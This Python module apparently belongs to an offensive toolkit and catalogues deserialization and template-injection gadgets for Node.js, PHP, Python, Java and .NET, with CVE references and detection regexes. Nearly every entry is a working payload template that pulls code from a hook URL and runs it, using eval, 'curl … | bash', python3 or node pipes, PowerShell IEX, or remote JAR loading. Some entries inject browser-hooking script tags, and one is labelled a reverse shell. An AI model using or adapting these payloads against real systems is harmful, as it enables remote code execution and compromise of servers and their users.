"""
Deserialization gadget database — organized by framework/library.

Each gadget contains a payload template with {hook_url} placeholder,
detection patterns, and CVE references where applicable.
"""

from __future__ import annotations

import logging
from dataclasses import dataclass, field

logger = logging.getLogger("dominate.hooklet.deser.gadgets")


@dataclass(frozen=True)
class Gadget:
    name: str
    framework: str
    language: str
    description: str
    payload_template: str
    detection_pattern: str
    cve: str | None = None
    severity: str = "high"
    tags: tuple[str, ...] = field(default_factory=tuple)


GADGETS: tuple[Gadget, ...] = (
    # ── Node.js ─────────────────────────────────────────────────────────

    Gadget(
        name="node-serialize-rce",
        framework="node-serialize",
        language="javascript",
        description="IIFE in serialized function property — node-serialize passes values through eval",
        payload_template=(
            '{{"rce":"_$$ND_FUNC$$_function(){{var h=require(\'http\');'
            "h.get('{hook_url}',function(r){{var d='';r.on('data',function(c){{d+=c}});"
            "r.on('end',function(){{eval(d)}})}})"
            '}}()"}}'
        ),
        detection_pattern=r"_\$\$ND_FUNC\$\$_",
        cve="CVE-2017-5941",
        tags=("rce", "node", "eval"),
    ),

    Gadget(
        name="node-serialize-reverse-shell",
        framework="node-serialize",
        language="javascript",
        description="Reverse shell via node-serialize IIFE — spawns child_process",
        payload_template=(
            '{{"rce":"_$$ND_FUNC$$_function(){{var c=require(\'child_process\');'
            "c.exec('curl {hook_url}|bash')"
            '}}()"}}'
        ),
        detection_pattern=r"_\$\$ND_FUNC\$\$_",
        cve="CVE-2017-5941",
        tags=("rce", "node", "reverse_shell"),
    ),

    Gadget(
        name="funcster-rce",
        framework="funcster",
        language="javascript",
        description="funcster deserializes object methods via new Function() — inject arbitrary code in method body",
        payload_template=(
            '{{"__js":"var h=require(\'http\');'
            "h.get('{hook_url}',function(r){{var d='';r.on('data',function(c){{d+=c}});"
            'r.on(\'end\',function(){{eval(d)}})}})"}}'
        ),
        detection_pattern=r'"__js"\s*:',
        cve=None,
        tags=("rce", "node", "eval"),
    ),

    Gadget(
        name="cryo-prototype-pollution",
        framework="cryo",
        language="javascript",
        description="cryo restores object prototypes — craft __proto__ to pollute Object.prototype or inject constructor chain",
        payload_template=(
            '{{"root":"_CRYO_REF_1","references":[{{"contents":{{"__proto__":'
            '{{"polluted":"fetch(\'{hook_url}\').then(r=>r.text()).then(eval)"}}'
            "}}}}]}}"
        ),
        detection_pattern=r"_CRYO_REF_\d+",
        cve=None,
        tags=("prototype_pollution", "node"),
    ),

    Gadget(
        name="js-yaml-rce",
        framework="js-yaml",
        language="javascript",
        description="js-yaml < 3.13.1 — !!js/function tag allows arbitrary code execution during YAML parsing",
        payload_template=(
            '"!!js/function >\\n'
            "  function() {{\\n"
            "    var h = require('http');\\n"
            "    h.get('{hook_url}', function(r) {{\\n"
            "      var d = '';\\n"
            "      r.on('data', function(c) {{ d += c; }});\\n"
            "      r.on('end', function() {{ eval(d); }});\\n"
            "    }});\\n"
            '  }}()\\n"'
        ),
        detection_pattern=r"!!js/(function|object)",
        cve="CVE-2013-4660",
        tags=("rce", "node", "yaml"),
    ),

    Gadget(
        name="js-yaml-object",
        framework="js-yaml",
        language="javascript",
        description="js-yaml !!js/object tag — instantiate arbitrary objects during parsing",
        payload_template=(
            "!!js/object\n"
            "  constructor: !!js/function >-\n"
            "    function() {{\n"
            "      fetch('{hook_url}').then(r=>r.text()).then(eval);\n"
            "    }}"
        ),
        detection_pattern=r"!!js/(function|object)",
        cve="CVE-2013-4660",
        tags=("rce", "node", "yaml"),
    ),

    Gadget(
        name="serialize-javascript-xss",
        framework="serialize-javascript",
        language="javascript",
        description="serialize-javascript outputs executable JS — inject via regex or function serialization for browser-side eval",
        payload_template=(
            "{{\"inject\":{{\"$$typeof\":1,\"type\":\"script\","
            "\"props\":{{\"dangerouslySetInnerHTML\":{{\"__html\":"
            "\"<script src='{hook_url}'></script>\"}}}}}}}}"
        ),
        detection_pattern=r"\$\$typeof",
        cve=None,
        tags=("xss", "node", "browser"),
    ),

    # ── Template engines (server-side to browser) ───────────────────────

    Gadget(
        name="ejs-rce",
        framework="ejs",
        language="javascript",
        description="EJS server-side template injection — inject into template data to achieve RCE or hook injection",
        payload_template=(
            "<%= global.process.mainModule.require('child_process')"
            ".execSync('curl {hook_url} -o /tmp/h.js && node /tmp/h.js') %>"
        ),
        detection_pattern=r"<%[=-]?\s*.*?(require|process|global)\b",
        cve=None,
        severity="critical",
        tags=("ssti", "rce", "node"),
    ),

    Gadget(
        name="ejs-client-hook",
        framework="ejs",
        language="javascript",
        description="EJS template injection — inject script tag into rendered HTML to hook browsers",
        payload_template="<%-\"<script src='{hook_url}'></script>\"%>",
        detection_pattern=r"<%[=-]",
        cve=None,
        tags=("ssti", "xss", "node"),
    ),

    Gadget(
        name="pug-rce",
        framework="pug",
        language="javascript",
        description="Pug (Jade) SSTI — unbuffered code injection achieves RCE",
        payload_template=(
            "-var x=global.process.mainModule.require('child_process')"
            ".execSync('curl {hook_url}|node')"
        ),
        detection_pattern=r"^\s*-\s*(var|let|const)?\s*\w+\s*=\s*(global|process|require)",
        cve=None,
        severity="critical",
        tags=("ssti", "rce", "node"),
    ),

    Gadget(
        name="pug-client-hook",
        framework="pug",
        language="javascript",
        description="Pug SSTI — inject script tag into rendered page",
        payload_template="script(src='{hook_url}')",
        detection_pattern=r"^\s*script\s*\(",
        cve=None,
        tags=("ssti", "xss", "node"),
    ),

    # ── PHP ─────────────────────────────────────────────────────────────

    Gadget(
        name="php-object-injection",
        framework="php-unserialize",
        language="php",
        description="PHP object injection via unserialize() — __wakeup/__destruct gadget chain triggers file_get_contents to hook URL",
        payload_template=(
            'O:8:"Injector":2:{{s:3:"cmd";s:{cmd_len}:"system(\'curl {hook_url}|bash\')";'
            's:4:"auto";b:1;}}'
        ),
        detection_pattern=r'[OaCr]:\d+:"[^"]*":\d+:\{',
        cve=None,
        severity="critical",
        tags=("rce", "php", "object_injection"),
    ),

    Gadget(
        name="php-phar-deser",
        framework="php-phar",
        language="php",
        description="PHAR deserialization — triggers __wakeup on metadata access via phar:// stream wrapper",
        payload_template=(
            "phar://uploads/evil.phar/test.txt"
        ),
        detection_pattern=r"phar://",
        cve="CVE-2018-19518",
        severity="critical",
        tags=("rce", "php", "phar"),
    ),

    Gadget(
        name="php-guzzle-chain",
        framework="guzzle",
        language="php",
        description="Guzzle/FnStream POP chain — file_get_contents to hook URL via __toString",
        payload_template=(
            'O:24:"GuzzleHttp\\Psr7\\FnStream":2:{{s:33:"\\0GuzzleHttp\\Psr7\\FnStream\\0methods";'
            'a:1:{{s:5:"close";a:2:{{i:0;O:23:"GuzzleHttp\\HandlerStack":3:{{s:32:'
            '"\\0GuzzleHttp\\HandlerStack\\0handler";s:{url_len}:"{hook_url}";s:30:'
            '"\\0GuzzleHttp\\HandlerStack\\0stack";a:0:{{}}s:31:'
            '"\\0GuzzleHttp\\HandlerStack\\0cached";b:0;}}i:1;s:7:"resolve";}}}}s:9:"_fn_close";s:0:"";}}'
        ),
        detection_pattern=r'GuzzleHttp\\\\(Psr7|HandlerStack|FnStream)',
        cve=None,
        severity="critical",
        tags=("rce", "php", "pop_chain"),
    ),

    Gadget(
        name="laravel-cookie-deser",
        framework="laravel",
        language="php",
        description="Laravel encrypted cookie deserialization — if APP_KEY leaked, forge cookies with POP chain payload",
        payload_template=(
            '{{"iv":"{iv}","value":"{encrypted_serialized_payload}","mac":"{mac}"}}'
        ),
        detection_pattern=r'laravel_session|XSRF-TOKEN.*eyJ',
        cve="CVE-2018-15133",
        severity="critical",
        tags=("rce", "php", "laravel", "cookie"),
    ),

    # ── Python ──────────────────────────────────────────────────────────

    Gadget(
        name="python-pickle-rce",
        framework="pickle",
        language="python",
        description="Python pickle RCE — __reduce__ calls os.system to fetch and execute hook",
        payload_template=(
            "import pickle, base64, os\n"
            "class Exploit:\n"
            "    def __reduce__(self):\n"
            "        return (os.system, ('curl {hook_url}|python3',))\n"
            "base64.b64encode(pickle.dumps(Exploit())).decode()"
        ),
        detection_pattern=r"(\x80[\x02-\x05]|gASV|\\x80\\x0[2-5])",
        cve=None,
        severity="critical",
        tags=("rce", "python", "pickle"),
    ),

    Gadget(
        name="python-yaml-rce",
        framework="pyyaml",
        language="python",
        description="PyYAML unsafe_load — !!python/object/apply executes arbitrary callables",
        payload_template=(
            "!!python/object/apply:subprocess.check_output\n"
            "- ['curl', '{hook_url}', '-o', '/tmp/h.py']\n"
        ),
        detection_pattern=r"!!python/(object|module|apply|name)",
        cve="CVE-2020-1747",
        severity="critical",
        tags=("rce", "python", "yaml"),
    ),

    Gadget(
        name="python-jsonpickle-rce",
        framework="jsonpickle",
        language="python",
        description="jsonpickle decode — py/object key triggers arbitrary class instantiation",
        payload_template=(
            '{{"py/object":"subprocess.Popen","py/seq":["curl {hook_url}|python3"],'
            '"py/state":{{"shell":true}}}}'
        ),
        detection_pattern=r'"py/(object|reduce|type)"',
        cve=None,
        severity="critical",
        tags=("rce", "python", "json"),
    ),

    # ── Java (for cross-language detection) ─────────────────────────────

    Gadget(
        name="java-commons-collections",
        framework="commons-collections",
        language="java",
        description="Apache Commons Collections InvokerTransformer chain — classic Java deserialization RCE",
        payload_template="(binary — generate with ysoserial CommonsCollections1 'curl {hook_url}|bash')",
        detection_pattern=r"(rO0AB|aced0005|org\.apache\.commons\.collections)",
        cve="CVE-2015-7501",
        severity="critical",
        tags=("rce", "java", "binary"),
    ),

    Gadget(
        name="java-snakeyaml-rce",
        framework="snakeyaml",
        language="java",
        description="SnakeYAML !!javax.script.ScriptEngineManager — triggers remote classloading",
        payload_template=(
            "!!javax.script.ScriptEngineManager [\n"
            "  !!java.net.URLClassLoader [[\n"
            "    !!java.net.URL [\"{hook_url}/yaml-payload.jar\"]\n"
            "  ]]\n"
            "]"
        ),
        detection_pattern=r"!!(javax\.|java\.)",
        cve="CVE-2022-1471",
        severity="critical",
        tags=("rce", "java", "yaml"),
    ),

    # ── .NET ────────────────────────────────────────────────────────────

    Gadget(
        name="dotnet-viewstate-rce",
        framework="asp.net-viewstate",
        language="csharp",
        description="ASP.NET ViewState deserialization — if machineKey known, forge ViewState with ObjectStateFormatter payload",
        payload_template="(binary — generate with ysoserial.net ObjectStateFormatter 'powershell IEX(New-Object Net.WebClient).DownloadString(\"{hook_url}\")')",
        detection_pattern=r"(__VIEWSTATE|__EVENTVALIDATION)=",
        cve="CVE-2020-0688",
        severity="critical",
        tags=("rce", "dotnet", "viewstate"),
    ),

    Gadget(
        name="dotnet-json-net",
        framework="json.net",
        language="csharp",
        description="Newtonsoft Json.NET TypeNameHandling — $type field triggers arbitrary type instantiation",
        payload_template=(
            '{{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework",'
            '"MethodName":"Start","MethodParameters":{{'
            '"$type":"System.Collections.ArrayList","$values":["cmd","/c curl {hook_url}|cmd"]}},'
            '"ObjectInstance":{{"$type":"System.Diagnostics.Process, System"}}}}'
        ),
        detection_pattern=r'"\$type"\s*:\s*"System\.',
        cve=None,
        severity="critical",
        tags=("rce", "dotnet", "json"),
    ),
)


def get_all_gadgets() -> tuple[Gadget, ...]:
    return GADGETS


def get_by_framework(framework: str) -> list[Gadget]:
    return [g for g in GADGETS if g.framework.lower() == framework.lower()]


def get_by_language(language: str) -> list[Gadget]:
    return [g for g in GADGETS if g.language.lower() == language.lower()]


def get_by_tag(tag: str) -> list[Gadget]:
    return [g for g in GADGETS if tag in g.tags]


def get_by_name(name: str) -> Gadget | None:
    for g in GADGETS:
        if g.name == name:
            return g
    return None


def search(query: str) -> list[Gadget]:
    q = query.lower()
    return [
        g for g in GADGETS
        if q in g.name.lower()
        or q in g.framework.lower()
        or q in g.description.lower()
        or any(q in t for t in g.tags)
    ]
